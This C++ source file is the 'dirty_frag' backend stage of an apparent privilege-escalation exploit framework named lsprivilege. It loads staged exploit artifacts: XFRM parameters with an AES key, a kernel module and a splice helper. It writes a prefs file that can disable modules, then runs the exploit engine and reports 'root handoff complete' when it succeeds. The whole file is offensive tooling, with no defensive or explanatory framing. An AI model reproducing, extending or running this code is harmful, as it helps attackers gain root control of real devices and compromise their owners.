#include "session/backend/dirty_frag_backend.hpp"

#include "session/backend/dirty_frag/engine_params.h"
#include "support/logging.h"

#include <cerrno>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <vector>

namespace lsprivilege::session::backend {
    namespace {
        struct DirtyFragXfrmRuntime {
            uint32_t encap_port;
            uint32_t sender_port;
            uint32_t spi;
            uint8_t aes_key[32];
        };

        bool read_file(const std::string &path, std::vector<unsigned char> *out) {
            FILE *f = std::fopen(path.c_str(), "rb");
            if (!f) return false;
            if (std::fseek(f, 0, SEEK_END) != 0) {
                std::fclose(f);
                return false;
            }
            const long length = std::ftell(f);
            if (length <= 0 || length > (64L << 20)) {
                std::fclose(f);
                return false;
            }
            if (std::fseek(f, 0, SEEK_SET) != 0) {
                std::fclose(f);
                return false;
            }
            out->resize(static_cast<size_t>(length));
            const size_t got = std::fread(out->data(), 1, out->size(), f);
            std::fclose(f);
            return got == out->size();
        }

        bool valid_dirty_frag_config(const lspriv_dirty_frag_config &cfg) noexcept {
            return cfg.vendor_target_index < 6U &&
                   cfg.hook_target_index < 2U &&
                   cfg.patch_retry_limit >= 1U && cfg.patch_retry_limit <= 32U &&
                   cfg.patch_retry_delay_us > 0U &&
                   cfg.marker_timeout_ms > 0U &&
                   cfg.trigger_delay_us > 0U;
        }

        bool write_prefs(const std::string &path, const lspriv_dirty_frag_config &cfg) {
            FILE *f = std::fopen(path.c_str(), "wb");
            if (!f) return false;
            std::fprintf(f,
                         "<?xml version='1.0' encoding='utf-8' standalone='yes' ?>\n"
                         "<map>\n"
                         "    <boolean name=\"soft_reboot\" value=\"%s\" />\n"
                         "    <boolean name=\"disable_modules\" value=\"%s\" />\n"
                         "</map>\n",
                         cfg.soft_reboot ? "true" : "false",
                         cfg.disable_modules ? "true" : "false");
            std::fclose(f);
            return true;
        }
    } // namespace

    template <class Middleware>
        requires std::same_as<Middleware, route::DirtyFragPolicy>
    StageResult DirtyFragPolicy::run(ExploitSession &session,
                                  const profile::kernel_offsets &decoded,
                                  const char *debug_dir, bool force_attack,
                                  VictimChain &chain) {
        (void) debug_dir;
        (void) force_attack;
        (void) chain;
        const lspriv_dirty_frag_config &cfg = decoded.dirty_frag;
        if (!valid_dirty_frag_config(cfg)) {
            pr_warning("dirty_frag: invalid route.dirty_frag configuration\n");
            return StageResult::CleanSkip;
        }
        const std::string root = session.runtime.home_dir + "/dirty_frag";
        const std::string runtime_path = root + "/xfrm.bin";
        const std::string ko_path = root + "/dirty_frag.ko";
        const std::string splice_path = root + "/splicehelper";
        const std::string prefs_path = root + "/prefs.xml";

        std::vector<unsigned char> runtime;
        std::vector<unsigned char> ko;
        std::vector<unsigned char> splice;
        if (!read_file(runtime_path, &runtime) ||
            runtime.size() < sizeof(DirtyFragXfrmRuntime) ||
            !read_file(ko_path, &ko) ||
            !read_file(splice_path, &splice)) {
            pr_warning("dirty_frag: missing staged runtime/artifacts in %s\n",
                     root.c_str());
            return StageResult::CleanSkip;
        }
        DirtyFragXfrmRuntime xfrm{};
        std::memcpy(&xfrm, runtime.data(), sizeof(xfrm));
        if (xfrm.encap_port == 0U || xfrm.sender_port == 0U || xfrm.spi == 0U) {
            pr_warning("dirty_frag: invalid XFRM runtime parameters\n");
            return StageResult::CleanSkip;
        }
        if (!write_prefs(prefs_path, cfg)) {
            pr_warning("dirty_frag: cannot write bootstrap prefs\n");
            return StageResult::CleanSkip;
        }

        lspriv_dirty_frag_engine_state *state = lspriv_dirty_frag_state();
        if (!state) return StageResult::Failed;
        std::memset(state, 0, sizeof(*state));
        state->encap_port = static_cast<int>(xfrm.encap_port);
        state->sender_port = static_cast<int>(xfrm.sender_port);
        state->spi = xfrm.spi;
        std::memcpy(state->aes_key, xfrm.aes_key, sizeof(state->aes_key));
        state->seq = 1;
        state->ko_data = ko.data();
        state->ko_len = ko.size();
        state->splice_data = splice.data();
        state->splice_len = splice.size();

        pr_info("dirty_frag: starting exploit with dynamically loaded profile\n");
        const int32_t rc = lspriv_dirty_frag_run();
        state->ko_data = nullptr;
        state->splice_data = nullptr;
        if (rc == 0) {
            pr_success("dirty_frag: root handoff complete\n");
            return StageResult::Done;
        }
        pr_warning("dirty_frag: exploit failed rc=%d\n", rc);
        return StageResult::Failed;
    }

    template StageResult DirtyFragPolicy::run<route::DirtyFragPolicy>(
            ExploitSession &, const profile::kernel_offsets &, const char *, bool,
            VictimChain &);
} // namespace lsprivilege::session::backend

extern "C" const lspriv_dirty_frag_config *lspriv_dirty_frag_cfg(void) {
    const auto &session = lsprivilege::session::g_exploit_session;
    if (!session.active_offsets) return nullptr;
    return &session.active_offsets->dirty_frag;
}

extern "C" lspriv_dirty_frag_engine_state *lspriv_dirty_frag_state(void) {
    return &lsprivilege::session::g_exploit_session.dirty_frag_state;
}
